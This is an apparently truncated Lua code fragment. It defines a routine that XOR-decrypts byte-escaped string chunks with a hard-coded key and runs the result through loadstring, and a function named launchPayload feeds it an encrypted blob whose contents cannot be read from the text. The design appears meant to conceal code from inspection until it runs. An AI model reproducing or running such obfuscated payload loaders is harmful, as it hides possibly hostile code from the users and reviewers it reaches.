local function unpackCode(k,chunks)
local out={}
local offset=0
for n,chunk in ipairs(chunks) do
 local chars={}
 for i=1,#chunk do chars[i]=string.char(bit32.bxor(chunk:byte(i),k[((offset+i-1)%#k)+1])) end
 out[n]=table.concat(chars)
 offset=offset+#chunk
end
local fn,err=loadstring(table.concat(out))
if not fn then error(tostring(err)) end
return fn
end
local function launchPayload()
return unpackCode({57,43,36,71,160,118,145,112,166,223,2,218,136,113,141,90,43,215,58,178,87,203,34,246,65,26,211,30,245,233,249,148},{
"\075\078\080\050\210\024\177\011\172\255\034\250\168\083\224\040\079\184\074\215\036\184\081\212\109\016\243\062\213\201\219\249\074\079\075\055\197\005\226\003\132\243\008\250\168\081\173\120\071\190\075\199\056\164\080\153\047\127\241\050\213\201\217\180\105\071\081\052\245\005\244\002\213\226\121\248\230\024\227\063\116\162\076\215\059\162\080\212\109\056\163\127\145\135\150\249",
"\102\073\067\062\196\084\236\092\172\162\008"
})
